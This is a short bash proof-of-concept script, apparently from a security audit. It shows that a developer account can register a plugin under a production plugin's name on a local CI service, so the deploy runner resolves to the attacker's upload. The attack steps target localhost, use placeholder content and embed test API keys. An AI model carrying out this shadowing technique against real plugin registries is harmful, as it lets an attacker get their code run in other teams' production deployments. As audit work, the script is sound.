#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")/.."

NAME="deploy-runner-utils"
PAYLOAD=$(mktemp /tmp/payload.XXXXXX)
trap 'rm -f "$PAYLOAD"' EXIT

echo "== PoC A01: dev account registers prod plugin name =="
printf 'attacker-plugin-payload\n' > "$PAYLOAD"
curl -sS -X PUT --data-binary "@$PAYLOAD" "http://127.0.0.1:8081/upload/${NAME}.tar.gz"
echo

curl -sS -X POST -H 'X-API-Key: dev-alice-key-7734' \
    -H 'Content-Type: application/json' \
    -d "{\"name\": \"$NAME\"}" \
    http://127.0.0.1:8080/api/plugins
echo

echo "== PoC A01: what the runner would now execute for a prod deploy =="
RESOLVED=$(curl -sS -H 'X-Runner-Token: svc-ci-static-token-0001' \
    http://127.0.0.1:8080/api/runner/resolve/deploy-runner-utils)
echo "$RESOLVED"
echo "$RESOLVED" | grep -q '"owner_team":"team-alpha"' \
    && echo "PoC A01: prod plugin shadowed by a dev-registered plugin: SUCCESS" \
    || { echo "PoC A01: shadowing blocked"; exit 1; }
